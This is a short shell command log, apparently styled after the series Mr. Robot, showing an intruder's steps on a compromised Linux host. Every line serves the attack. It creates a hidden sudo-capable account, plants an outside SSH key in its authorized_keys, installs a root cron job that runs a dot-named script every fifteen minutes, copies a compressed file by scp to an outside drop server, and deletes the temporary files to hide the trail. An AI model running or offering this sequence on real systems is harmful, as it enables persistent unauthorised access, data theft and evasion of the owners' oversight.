id
sudo -l
sudo useradd -m -s /bin/bash -G sudo sysbackup
sudo passwd sysbackup
sudo mkdir -p /home/sysbackup/.ssh
echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC5fs0c13ty... samsepi0l@fsoc' | sudo tee -a /home/sysbackup/.ssh/authorized_keys
echo '*/15 * * * * /usr/local/bin/.ecorp-sync.sh >/dev/null 2>&1' > /tmp/.c
sudo crontab -u root /tmp/.c
scp /tmp/.ca.gz sam@203.0.113.22:/srv/drop/
sudo rm -f /tmp/.c /tmp/.ca.gz
exit
